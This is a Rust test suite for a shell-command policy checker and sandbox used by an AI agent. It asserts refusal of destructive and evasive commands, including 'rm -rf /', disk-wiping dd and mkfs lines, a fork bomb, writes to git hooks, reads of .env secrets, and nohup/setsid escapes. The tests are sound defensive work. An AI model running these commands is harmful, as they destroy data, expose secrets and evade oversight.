    fn refusal_canary_never_spawns_marker() {
        let (dir, _guard) = tmp_dir("canary");
        let marker = dir.join("marker.txt");
        let cmd = format!("echo {CANARY_DISASTER_FUSE_TOKEN} > {}", marker.display());
        let res = run(
            &cmd,
            &dir,
            Duration::from_secs(10),
            &crate::config::SandboxConfig::default(),
        );
        assert!(matches!(
            res,
            Err(ShellError::Policy(ShellPolicyError::DeadManFuse))
        ));
        assert!(!marker.exists(), "refused command must never spawn");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn timeout_kills_process_group() {
        let (dir, _guard) = tmp_dir("timeout");
        let out = run(
            "sleep 30",
            &dir,
            Duration::from_millis(300),
            &crate::config::SandboxConfig::default(),
        )
        .unwrap();
        assert_eq!(out.exit_code, 124);
        assert!(out.stderr.contains("timed out"));
        assert!(out.duration_ms < 5000.0, "duration was {}", out.duration_ms);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn timeout_returns_promptly_and_preserves_output_with_grandchild_pipe_holders() {
        let (dir, _guard) = tmp_dir("timeout_pipe_drain");
        let cmd = "echo PRE_TIMEOUT_STDOUT; echo PRE_TIMEOUT_STDERR >&2; sleep 30 | cat";
        let out = run(
            cmd,
            &dir,
            Duration::from_millis(300),
            &crate::config::SandboxConfig::default(),
        )
        .unwrap();
        assert_eq!(out.exit_code, 124);
        assert!(
            out.stdout.contains("PRE_TIMEOUT_STDOUT"),
            "pre-timeout stdout must be preserved: {:?}",
            out.stdout
        );
        assert!(
            out.stderr.contains("PRE_TIMEOUT_STDERR"),
            "pre-timeout stderr must be preserved: {:?}",
            out.stderr
        );
        assert!(
            out.stderr.contains("[Command timed out after 300ms]"),
            "missing timeout marker: {:?}",
            out.stderr
        );
        assert!(
            out.duration_ms < 3000.0,
            "timed-out pipeline must return promptly (<3000ms), took {}ms",
            out.duration_ms
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn output_cap_truncates() {
        let (dir, _guard) = tmp_dir("cap");
        let out = run(
            "head -c 300000 /dev/zero | tr '\\0' 'a'",
            &dir,
            Duration::from_secs(10),
            &crate::config::SandboxConfig::default(),
        )
        .unwrap();
        assert_eq!(out.exit_code, 0);
        assert!(out.truncated);
        assert_eq!(out.stdout.len(), MAX_CAPTURE_BYTES);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    #[cfg(target_os = "linux")]
    fn landlock_confinement_blocks_unauthorized_paths() {
        let (dir, _guard) = tmp_dir("landlock");
        let out_ok = run(
            "echo hello > ok.txt",
            &dir,
            Duration::from_secs(10),
            &crate::config::SandboxConfig::default(),
        )
        .unwrap();
        assert_eq!(out_ok.exit_code, 0);
        assert!(dir.join("ok.txt").exists());

        let out_denied = run(
            "touch /etc/test_landlock_fail 2>&1 || ls /root 2>&1",
            &dir,
            Duration::from_secs(10),
            &crate::config::SandboxConfig::default(),
        )
        .unwrap();
        let combined = format!("{} {}", out_denied.stdout, out_denied.stderr);
        assert!(
            combined.contains("Permission denied") || combined.contains("denied"),
            "Landlock must deny unauthorized paths: {combined}"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    #[cfg(target_os = "linux")]
    fn landlock_allows_dev_null_writes_and_toolchains() {
        let (dir, _guard) = tmp_dir("landlock_devnull");
        let out_devnull = run(
            "echo test > /dev/null 2>&1",
            &dir,
            Duration::from_secs(10),
            &crate::config::SandboxConfig::default(),
        )
        .unwrap();
        assert_eq!(
            out_devnull.exit_code, 0,
            "Writing to /dev/null must succeed: {out_devnull:?}"
        );

        if std::env::var_os("HOME")
            .map(|h| PathBuf::from(h).join(".cargo/bin/cargo").exists())
            .unwrap_or(false)
        {
            let out_cargo = run(
                "cargo --version",
                &dir,
                Duration::from_secs(10),
                &crate::config::SandboxConfig::default(),
            )
            .unwrap();
            assert_eq!(
                out_cargo.exit_code, 0,
                "cargo --version must succeed under Landlock: {out_cargo:?}"
            );
        }
        let _ = std::fs::remove_dir_all(&dir);
    }
}

// ---------------------------------------------------------------------------
// Quote- and heredoc-aware scanning regression tests
// ---------------------------------------------------------------------------

#[cfg(test)]
mod quote_heredoc_tests {
    use super::*;

    #[test]
    fn single_quoted_awk_program_is_not_an_unexpanded_reference() {
        assert!(validate_policy("awk '$1>900 && $1<1300' data.txt").is_ok());
        assert!(validate_policy("awk '{print $2}' file").is_ok());
        assert!(validate_policy("grep '$HOME' notes.txt").is_ok());
    }

    #[test]
    fn quoted_delimiter_heredoc_body_is_opaque_data() {
        for opener in [
            "python3 - << 'EOF'",
            "python3 - << \"EOF\"",
            "python3 - << \\EOF",
            "python3 - <<- 'EOF'",
        ] {
            let cmd =
                format!("{opener}\nlet x = ${{y}} + 1;\nrm /etc/passwd\necho $x\nEOF\necho done");
            assert!(
                validate_policy(&cmd).is_ok(),
                "quoted-delimiter heredoc must not be scanned: {cmd}"
            );
        }
    }

    #[test]
    fn unquoted_delimiter_heredoc_body_stays_scannable() {
        // No quotes on the delimiter: the body undergoes expansion, so the
        // destructive operand inside it is still refused.
        let cmd = "cat << EOF
rm -rf /
EOF";
        assert!(matches!(
            validate_policy(cmd),
            Err(ShellPolicyError::ProtectedRoot(_, _))
        ));
    }

    #[test]
    fn latex_and_prose_in_quotes_are_not_protected_paths() {
        assert!(validate_policy("echo 'see /etc/passwd for details'").is_ok());
        assert!(validate_policy("echo \"the path /usr/lib is protected\"").is_ok());
        assert!(
            validate_policy(
                "cat << 'NOTE'
write to /etc/hosts carefully
NOTE"
            )
            .is_ok()
        );
    }

    #[test]
    fn genuine_policy_still_enforced_around_quotes() {
        // Unquoted destructive verbs are refused regardless of nearby quotes.
        assert!(matches!(
            validate_policy("rm -rf /"),
            Err(ShellPolicyError::ProtectedRoot(_, _))
        ));
        assert!(matches!(
            validate_policy("rm -rf $HOME"),
            Err(ShellPolicyError::UnexpandedReference(_))
        ));
        assert!(matches!(
            validate_policy("echo $(rm -rf /)"),
            Err(ShellPolicyError::ProtectedRoot(_, _))
        ));
        assert!(matches!(
            validate_policy("nohup sleep 30"),
            Err(ShellPolicyError::DetachedProcess(_))
        ));
        // A quoted heredoc does not shield a real command outside it.
        let cmd = "python3 - << 'EOF'
print(1)
EOF
rm -rf /";
        assert!(matches!(
            validate_policy(cmd),
            Err(ShellPolicyError::ProtectedRoot(_, _))
        ));
    }

    #[test]
    fn single_quoted_heredoc_body_substitutions_are_literal() {
        // Backticks and `$()` inside a single-quoted heredoc body are inert
        // literal data: neither is a substitution, so neither may trigger a
        // scan-based refusal — in any delimiter quoting spelling (the closing
        // delimiter must match the armed word exactly; a mismatched word
        // leaves the body unterminated and scanner-visible).
        for (opener, closer) in [
            ("cat <<'EOF'", "EOF"),
            ("cat <<-'EOF'", "EOF"),
            ("cat <<'NOTE'", "NOTE"),
        ] {
            let cmd =
                format!("{opener}\nrun `rm -rf /` and $(rm -rf /) literally\n{closer}\necho done");
            assert!(
                validate_policy(&cmd).is_ok(),
                "quoted-heredoc body must be inert literal data: {cmd}"
            );
        }
    }

    #[test]
    fn unquoted_heredoc_body_substitutions_stay_scannable() {
        // No quotes on the delimiter: the body undergoes expansion, so a
        // substitution inside it is still scanned and refused.
        let cmd = "cat <<EOF
run $(rm -rf /)
EOF";
        assert!(matches!(
            validate_policy(cmd),
            Err(ShellPolicyError::ProtectedRoot(_, _))
        ));
        let cmd = "cat <<EOF
run `rm -rf /`
EOF";
        assert!(matches!(
            validate_policy(cmd),
            Err(ShellPolicyError::ProtectedRoot(_, _))
        ));
    }

    #[test]
    fn quoted_heredoc_does_not_shield_command_after_delimiter() {
        // The opaque span covers the body only: a destructive command on the
        // line after the closing delimiter is still refused.
        let cmd = "cat <<'EOF'
anything `safe` here
EOF
rm -rf /";
        assert!(matches!(
            validate_policy(cmd),
            Err(ShellPolicyError::ProtectedRoot(_, _))
        ));
    }

    #[test]
    fn powershell_variable_reads_are_not_unexpanded_references() {
        // Benign PowerShell variable reads must not trip the unexpanded-
        // reference or protected-root rules on their own.
        for cmd in [
            "Write-Output $LASTEXITCODE",
            "Get-ChildItem | ForEach-Object { $_.Name }",
            "if ($?) { Write-Host ok }",
            "Write-Output $env:TEMP",
            r"Copy-Item $env:TEMP\a.txt $env:TEMP\b.txt",
        ] {
            assert!(validate_policy(cmd).is_ok(), "must not be refused: {cmd}");
        }
    }

    #[test]
    fn powershell_reads_do_not_shield_real_injection() {
        // The allowance is variable reads only: a destructive operation on a
        // protected path is still refused whether the path is literal or a
        // variable read.
        assert!(matches!(
            validate_policy("Remove-Item C:\\Windows\\System32 -Recurse -Force"),
            Err(ShellPolicyError::ProtectedRoot(_, _))
        ));
        assert!(matches!(
            validate_policy("Remove-Item $env:SystemRoot -Recurse -Force"),
            Err(ShellPolicyError::UnexpandedReference(_))
        ));
        assert!(matches!(
            validate_policy("Get-ChildItem; rm -rf /"),
            Err(ShellPolicyError::ProtectedRoot(_, _))
        ));
    }
}

// ---------------------------------------------------------------------------
// UTF-8 regression tests
// ---------------------------------------------------------------------------

#[cfg(test)]
mod utf8_regression {
    use super::*;

    #[test]
    fn subshell_with_multibyte_still_blocked() {
        assert!(matches!(
            validate_policy("(→a) (rm -rf /)"),
            Err(ShellPolicyError::ProtectedRoot(_, _))
        ));
        assert!(matches!(
            validate_policy("echo → (rm -rf /)"),
            Err(ShellPolicyError::ProtectedRoot(_, _))
        ));
        assert!(matches!(
            validate_policy("(rm -rf /) →"),
            Err(ShellPolicyError::ProtectedRoot(_, _))
        ));
        assert!(matches!(
            validate_policy("{ →; rm -rf /; }"),
            Err(ShellPolicyError::ProtectedRoot(_, _))
        ));
    }

    #[test]
    fn case_body_with_multibyte_still_blocked() {
        assert!(matches!(
            validate_policy("case $X in →) rm -rf / ;; esac"),
            Err(ShellPolicyError::ProtectedRoot(_, _))
        ));
        assert!(validate_policy("case $X in a) rm -rf 📦 ;; b) echo done ;; esac").is_ok());
        assert!(validate_policy("case $X in →) echo ok ;; esac").is_ok());
    }

    #[test]
    fn substitution_with_multibyte_does_not_panic() {
        assert!(validate_policy("echo $(→a)").is_ok());
        assert!(validate_policy("echo $(📦✨)").is_ok());
        assert!(validate_policy("echo `→→→`").is_ok());
        assert!(matches!(
            validate_policy("echo $(→; rm -rf /)"),
            Err(ShellPolicyError::ProtectedRoot(_, _))
        ));
    }

    #[test]
    fn device_operand_with_multibyte_does_not_panic() {
        assert!(validate_policy("rm /dev/s→").is_ok());
        assert!(validate_policy("rm /dev/h→").is_ok());
        assert!(validate_policy("rm /dev/nvme📦").is_ok());
        assert!(matches!(
            validate_policy("rm /dev/sda"),
            Err(ShellPolicyError::ProtectedRoot(_, _))
        ));
        assert!(matches!(
            validate_policy("rm /dev/nvme0n1"),
            Err(ShellPolicyError::ProtectedRoot(_, _))
        ));
    }

    #[test]
    fn benign_multibyte_commands_pass() {
        assert!(validate_policy("echo → 📦 ✨").is_ok());
        assert!(validate_policy("echo \"→→→\"").is_ok());
        assert!(validate_policy("echo 你好 world").is_ok());
        assert!(validate_policy("echo →; echo 📦; echo →").is_ok());
        assert!(validate_policy("echo $(→) && echo 📦").is_ok());
        assert!(validate_policy("ls → && cat 📦").is_ok());
    }

    #[test]
    fn multibyte_neighbor_of_delimiters_still_correct() {
        assert!(validate_policy("echo →{rm").is_ok());
        assert!(validate_policy("echo 📦{x").is_ok());
        assert!(matches!(
            validate_policy("{ rm -rf / →; }"),
            Err(ShellPolicyError::ProtectedRoot(_, _))
        ));
        assert!(matches!(
            validate_policy("→ (rm -rf /)"),
            Err(ShellPolicyError::ProtectedRoot(_, _))
        ));
        assert!(matches!(
            validate_policy("echo →$(rm -rf /)"),
            Err(ShellPolicyError::ProtectedRoot(_, _))
        ));
        assert!(validate_policy("echo →(x").is_ok());
        assert!(validate_policy("case $X in a) echo ok ;; esac").is_ok());
        assert!(matches!(
            validate_policy("case $X in →in) rm -rf / ;; esac"),
            Err(ShellPolicyError::ProtectedRoot(_, _))
        ));
    }
}

// ---------------------------------------------------------------------------
// Orphaned-grandchild regression tests: grandchildren holding pipes,
// detached-process timeout escapes, and scanner refusal of session-escape
// utilities (nohup / setsid / disown).
// ---------------------------------------------------------------------------

#[cfg(test)]
mod orphaned_grandchild_tests {
    use super::*;

    fn tmp_dir(tag: &str) -> (PathBuf, crate::platform::TempDirGuard) {
        let guard = crate::platform::TempDirGuard::new(&format!("castor_shell_orphan_gc_{tag}"));
        (guard.path().to_path_buf(), guard)
    }

    /// Bash-safe (forward-slash) spelling of a marker path so Git Bash and
    /// POSIX bash resolve the exact same file the Rust side checks.
    fn marker_path(dir: &Path, name: &str) -> String {
        dir.join(name).to_string_lossy().replace('\\', "/")
    }

    /// Wait until `cond()` is true or `budget` elapses, polling every 25 ms.
    /// The guarantee window equals the orphan's fuse; the poll exits the
    /// instant the condition holds instead of always burning a fixed sleep.
    async fn poll_until<F: Fn() -> bool>(cond: F, budget: Duration) {
        let deadline = tokio::time::Instant::now() + budget;
        while tokio::time::Instant::now() < deadline {
            if cond() {
                return;
            }
            tokio::time::sleep(Duration::from_millis(25)).await;
        }
    }

    // -- Test A: normal exit with a pipe-holding grandchild ----------------

    #[tokio::test]
    async fn normal_exit_with_pipe_holder_grandchild_returns_promptly_and_kills_orphan() {
        let (dir, _guard) = tmp_dir("pipe_holder");
        let marker = marker_path(&dir, "orphan_a");
        // The backgrounded grandchild inherits the piped stdout/stderr and
        // would touch the marker 8s later; the direct child exits 0 at once.
        // An unbounded `tokio::join!(out_task, err_task)` on the normal-exit
        // branch hangs forever because the grandchild keeps both pipes open,
        // so the 5s harness timeout below fires first.
        let cmd = format!("( sleep 8; touch '{marker}' ) & echo START; exit 0");
        let res = tokio::time::timeout(
            Duration::from_secs(5),
            run_async(
                &cmd,
                &dir,
                Duration::from_secs(5),
                false,
                &jobs::BackgroundJobRegistry::new(),
                &crate::config::SandboxConfig::default(),
            ),
        )
        .await
        .expect("run_async must return promptly when a grandchild holds the pipes open");
        let out = res.unwrap();
        assert_eq!(out.exit_code, 0);
        assert!(out.stdout.contains("START"), "stdout: {:?}", out.stdout);
        // A hypothetical surviving orphan would touch the marker on its 8 s
        // fuse; poll that window (exits the instant the marker appears) so the
        // guarantee costs nothing beyond the fuse when the tree died.
        poll_until(|| dir.join("orphan_a").exists(), Duration::from_secs(9)).await;
        assert!(
            !dir.join("orphan_a").exists(),
            "orphan grandchild survived the shell call"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    // -- Test B: process-tree termination on timeout (detached child) ------

    #[tokio::test]
    async fn timeout_terminates_entire_tree_and_leaves_no_orphans() {
        let (dir, _guard) = tmp_dir("timeout_tree");
        let marker = marker_path(&dir, "orphan_b");
        // Backgrounded grandchild (8s fuse marker) plus a foreground sleeper
        // that forces the timeout. The whole tree — including the backgrounded
        // grandchild — must die with the call; a surviving orphan would touch
        // the marker within its 8s fuse, which the poll below covers.
        let cmd = format!("( sleep 8; touch '{marker}' ) & sleep 30");
        let res = tokio::time::timeout(
            Duration::from_secs(10),
            run_async(
                &cmd,
                &dir,
                Duration::from_millis(800),
                false,
                &jobs::BackgroundJobRegistry::new(),
                &crate::config::SandboxConfig::default(),
            ),
        )
        .await
        .expect("timed-out process tree must be terminated promptly");
        let out = res.unwrap();
        assert_eq!(out.exit_code, 124);
        assert!(out.stderr.contains("timed out"), "{:?}", out.stderr);
        // Cover the orphan's full fuse window: poll until the marker would
        // have appeared, then assert it never did.
        poll_until(|| dir.join("orphan_b").exists(), Duration::from_secs(9)).await;
        assert!(
            !dir.join("orphan_b").exists(),
            "detached grandchild survived timeout termination"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// Executor-level guard for a `setsid` escape on POSIX. The scanner bans
    /// `setsid` at the policy layer (see `scanner_refuses_nohup_setsid_disown_everywhere`);
    /// this exercises `process::execute` directly and only asserts the prompt
    /// timeout return. The escaped child is deliberately short-lived (5s) so
    /// it cannot outlive CI even where setsid escapes the process group.
    #[cfg(unix)]
    #[tokio::test]
    async fn setsid_child_does_not_delay_timeout_return() {
        let (dir, _guard) = tmp_dir("setsid");
        let res = tokio::time::timeout(
            Duration::from_secs(8),
            super::process::execute(
                "setsid sh -c 'sleep 5' & sleep 30",
                &dir,
                Duration::from_millis(800),
                false,
                &super::jobs::BackgroundJobRegistry::new(),
                &crate::config::SandboxConfig::default(),
            ),
        )
        .await
        .expect("setsid escape must not delay the timeout return");
        assert_eq!(res.unwrap().exit_code, 124);
        let _ = std::fs::remove_dir_all(&dir);
    }

    // -- Test C: scanner ban on nohup / setsid / disown --------------------

    #[test]
    fn scanner_refuses_nohup_setsid_disown_everywhere() {
        let cmds = [
            "nohup sleep 30",
            "setsid sleep 30",
            "disown %1",
            "sleep 1 && nohup cargo build",
            "echo a | setsid cat",
            "true; disown",
            "( nohup sleep 30 )",
            "{ setsid sleep 30; }",
            "x=$(setsid sleep 5); echo done",
            "sudo nohup echo x",
            "env FOO=1 disown",
            // Path-qualified spellings: the
            // command name resolves through PATH, so an absolute or relative
            // path to the detachment utility is an equally valid command
            // position and must not slip past the bare-name ban.
            "/usr/bin/nohup sleep 30",
            "./nohup sleep 30",
            "C:\\tools\\setsid.exe sleep 30",
            "sleep 1 && /usr/bin/setsid cat x",
        ];
        for cmd in cmds {
            let res = validate_policy(cmd);
            assert!(res.is_err(), "expected refusal for detached escape: {cmd}");
            let msg = res.unwrap_err().to_string();
            for needle in [
                "was not run",
                "binding security decision",
                "Do NOT bypass",
                "cloud peer / operator",
            ] {
                assert!(
                    msg.contains(needle),
                    "refusal for '{cmd}' missing '{needle}': {msg}"
                );
            }
        }
    }

    #[test]
    fn scanner_detached_ban_has_no_false_positives() {
        for cmd in [
            "echo nohup",
            "echo setsid disown",
            "cat setsid_notes.txt",
            "grep disown README.md",
            "ls -la nohup.out",
            "mv nohup.log ./archive/",
            "echo 'disown this' > notes.txt",
            "cargo test disown",
        ] {
            assert!(validate_policy(cmd).is_ok(), "false positive on '{cmd}'");
        }
    }
}

// ---------------------------------------------------------------------------
// Sandbox-level target guards (.git/hooks, .git/config, .env)
// ---------------------------------------------------------------------------

#[cfg(test)]
mod sandbox_target_guard_tests {
    use super::*;

    fn validate_level(cmd: &str, level: SandboxLevel) -> Result<(), ShellPolicyError> {
        validate_with_context(cmd, Path::new(DEFAULT_CWD), Path::new(DEFAULT_HOME), level)
    }

    #[test]
    fn git_hooks_write_blocked_strict_and_standard() {
        for level in [SandboxLevel::Strict, SandboxLevel::Standard] {
            assert!(matches!(
                validate_level("echo x > .git/hooks/pre-commit", level),
                Err(ShellPolicyError::ProtectedSandboxTarget(_, _))
            ));
            assert!(matches!(
                validate_level("chmod +x .git/hooks/pre-push", level),
                Err(ShellPolicyError::ProtectedSandboxTarget(_, _))
            ));
            assert!(matches!(
                validate_level("cp hook.sh .git/hooks/", level),
                Err(ShellPolicyError::ProtectedSandboxTarget(_, _))
            ));
            assert!(matches!(
                validate_level("rm -rf .git/hooks", level),
                Err(ShellPolicyError::ProtectedSandboxTarget(_, _))
            ));
        }
    }

    #[test]
    fn git_config_write_blocked_strict_and_standard() {
        for level in [SandboxLevel::Strict, SandboxLevel::Standard] {
            assert!(matches!(
                validate_level("echo '[user]' > .git/config", level),
                Err(ShellPolicyError::ProtectedSandboxTarget(_, _))
            ));
            assert!(matches!(
                validate_level("git config --file .git/config user.email x@y.z", level),
                Err(ShellPolicyError::ProtectedSandboxTarget(_, _))
            ));
        }
    }

    #[test]
    fn git_metadata_guards_inactive_under_permissive() {
        for cmd in [
            "echo x > .git/hooks/pre-commit",
            "echo '[user]' > .git/config",
        ] {
            assert!(
                validate_level(cmd, SandboxLevel::Permissive).is_ok(),
                "permissive must not apply the git-metadata guard: {cmd}"
            );
        }
    }

    #[test]
    fn env_secret_read_blocked_strict_only() {
        assert!(matches!(
            validate_level("cat .env", SandboxLevel::Strict),
            Err(ShellPolicyError::ProtectedSandboxTarget(_, _))
        ));
        assert!(matches!(
            validate_level("cat .env.local", SandboxLevel::Strict),
            Err(ShellPolicyError::ProtectedSandboxTarget(_, _))
        ));
        for template in [".env.example", ".env.sample", ".env.template"] {
            assert!(
                validate_level(&format!("cat {template}"), SandboxLevel::Strict).is_ok(),
                "safe template must stay readable under strict: {template}"
            );
        }
        for level in [SandboxLevel::Standard, SandboxLevel::Permissive] {
            assert!(
                validate_level("cat .env", level).is_ok(),
                ".env reads are only gated under strict"
            );
        }
    }

    #[test]
    fn benign_commands_unaffected_by_guards() {
        for cmd in [
            "git status",
            "git log --oneline",
            "cat README.md",
            "cat .env.example",
            "ls .git/HEAD",
            "echo hello",
        ] {
            for level in [
                SandboxLevel::Strict,
                SandboxLevel::Standard,
                SandboxLevel::Permissive,
            ] {
                assert!(
                    validate_level(cmd, level).is_ok(),
                    "'{cmd}' must pass under {level:?}"
                );
            }
        }
    }

    #[test]
    fn guard_survives_shell_wrapper_recursion() {
        assert!(matches!(
            validate_level(
                "bash -c 'echo x > .git/hooks/pre-commit'",
                SandboxLevel::Standard
            ),
            Err(ShellPolicyError::ProtectedSandboxTarget(_, _))
        ));
    }
}

mod permissive_tests {
    use super::*;

    type FootgunCheck = fn(&ShellPolicyError) -> bool;

    fn is_protected_root(e: &ShellPolicyError) -> bool {
        matches!(e, ShellPolicyError::ProtectedRoot(_, _))
    }

    fn is_prohibited_pattern(e: &ShellPolicyError) -> bool {
        matches!(e, ShellPolicyError::ProhibitedPattern(_))
    }

    fn validate(cmd: &str, level: SandboxLevel) -> Result<(), ShellPolicyError> {
        validate_with_context(cmd, Path::new(DEFAULT_CWD), Path::new(DEFAULT_HOME), level)
    }

    /// Routine container/install commands: blocked under `Strict`/`Standard`
    /// (host protection unchanged), allowed under `Permissive`.
    const ROUTINE_CONTAINER_CMDS: &[&str] = &[
        "cp foo /usr/local/bin/foo",
        "rm -f /var/www/html/a.html",
        "rm -f /etc/nginx/sites-enabled/default",
        "nohup python3 -m http.server",
        "setsid nohup povray -b test.pov",
    ];

    #[test]
    fn routine_container_commands_blocked_at_strict_and_standard() {
        for level in [SandboxLevel::Strict, SandboxLevel::Standard] {
            for cmd in ROUTINE_CONTAINER_CMDS {
                let err = validate(cmd, level)
                    .expect_err("must stay blocked as the default host protection");
                assert!(
                    matches!(
                        err,
                        ShellPolicyError::ProtectedRoot(_, _)
                            | ShellPolicyError::DetachedProcess(_)
                    ),
                    "'{cmd}' under {level:?} must be refused with a root/detachment refusal, got {err:?}"
                );
            }
        }
    }

    #[test]
    fn routine_container_commands_allowed_under_permissive() {
        for cmd in ROUTINE_CONTAINER_CMDS {
            assert!(
                validate(cmd, SandboxLevel::Permissive).is_ok(),
                "'{cmd}' must be allowed under Permissive"
            );
        }
    }

    /// Catastrophic footguns stay blocked at every level, `Permissive`
    /// included. (`chmod -R 777 /` rewrites the filesystem root's own
    /// permission bits, so it rides the root protection.)
    #[test]
    fn catastrophic_footguns_blocked_at_every_level() {
        let footguns: &[(&str, FootgunCheck)] = &[
            ("rm -rf /", is_protected_root),
            ("rm -rf /*", is_protected_root),
            ("chmod -R 777 /", is_protected_root),
            ("mkfs.ext4 /dev/sda1", is_prohibited_pattern),
            ("dd if=/dev/zero of=/dev/sda", is_prohibited_pattern),
            (":(){ :|:& };:", is_prohibited_pattern),
        ];
        for level in [
            SandboxLevel::Strict,
            SandboxLevel::Standard,
            SandboxLevel::Permissive,
        ] {
            for (cmd, matches) in footguns {
                match validate(cmd, level) {
                    Ok(()) => panic!("'{cmd}' under {level:?} must stay blocked, but passed"),
                    Err(err) => assert!(
                        matches(&err),
                        "'{cmd}' under {level:?} must be refused with the policy error, got {err:?}"
                    ),
                }
            }
        }
    }

    #[test]
    fn permissive_keeps_root_home_and_dev_protection() {
        for cmd in [
            "rm -rf /home/user",
            "rm -rf /root",
            "rm -rf ~",
            "rm -rf /dev/sda",
            "rm -rf /c",
            "rm -rf ~alice",
        ] {
            assert!(
                matches!(
                    validate(cmd, SandboxLevel::Permissive),
                    Err(ShellPolicyError::ProtectedRoot(_, _))
                        | Err(ShellPolicyError::ProhibitedPattern(_))
                ),
                "'{cmd}' must stay protected under Permissive"
            );
        }
        // Raw block-device writes stay refused by the pattern gate.
        for cmd in [
            "dd if=/dev/zero of=/dev/nvme0n1",
            "dd if=/dev/urandom of=/dev/sda",
        ] {
            assert!(
                matches!(
                    validate(cmd, SandboxLevel::Permissive),
                    Err(ShellPolicyError::ProhibitedPattern(_))
                ),
                "'{cmd}' must stay refused under Permissive"
            );
        }
    }

    #[test]
    fn permissive_opt_app_tree_is_writable() {
        assert!(validate("cp app /opt/myapp/bin/myapp", SandboxLevel::Permissive).is_ok());
        assert!(matches!(
            validate("cp app /opt/myapp/bin/myapp", SandboxLevel::Standard),
            Err(ShellPolicyError::ProtectedRoot(_, _))
        ));
    }

    /// `setsid` joins the permissive detachment lane: allowed under
    /// `Permissive`, still refused under `Strict`/`Standard`.
    #[test]
    fn permissive_allows_setsid_strict_and_standard_refuse() {
        for level in [SandboxLevel::Strict, SandboxLevel::Standard] {
            assert!(
                matches!(
                    validate("setsid sleep 30", level),
                    Err(ShellPolicyError::DetachedProcess(_))
                ),
                "setsid must stay refused under {level:?}"
            );
        }
        assert!(validate("setsid sleep 30", SandboxLevel::Permissive).is_ok());
        assert!(validate("setsid nohup povray -b test.pov", SandboxLevel::Permissive).is_ok());
    }

    /// Running an existing script (`bash <path>` / `sh <path>`) is allowed
    /// under `Permissive`; `Strict`/`Standard` keep failing closed, and the
    /// catastrophic guards still bind under `Permissive`.
    #[test]
    fn permissive_allows_script_path_execution() {
        let dir = std::env::temp_dir().join("castor-permissive-script-test");
        std::fs::create_dir_all(&dir).unwrap();
        let script = dir.join("run.sh");
        std::fs::write(&script, "#!/bin/sh\necho hi\n").unwrap();
        let script_str = script.to_string_lossy().to_string();
        for cmd in [
            format!("bash {}", script_str),
            format!("sh {}", script_str),
        ] {
            for level in [SandboxLevel::Strict, SandboxLevel::Standard] {
                assert!(
                    matches!(
                        validate(&cmd, level),
                        Err(ShellPolicyError::ProhibitedPattern(_))
                    ),
                    "'{cmd}' must stay refused under {level:?}"
                );
            }
            assert!(
                validate(&cmd, SandboxLevel::Permissive).is_ok(),
                "'{cmd}' must be allowed under Permissive"
            );
        }
        // A protected script target stays refused even under Permissive
        // (the file is absent, so the invocation fails closed as well).
        assert!(validate("bash /root/evil.sh", SandboxLevel::Permissive).is_err());
        // Inline `-c` wrappers keep their existing inspection path.
        assert!(matches!(
            validate("bash -c 'rm -rf /'", SandboxLevel::Permissive),
            Err(ShellPolicyError::ProtectedRoot(_, _))
        ));
        let _ = std::fs::remove_dir_all(&dir);
    }
}
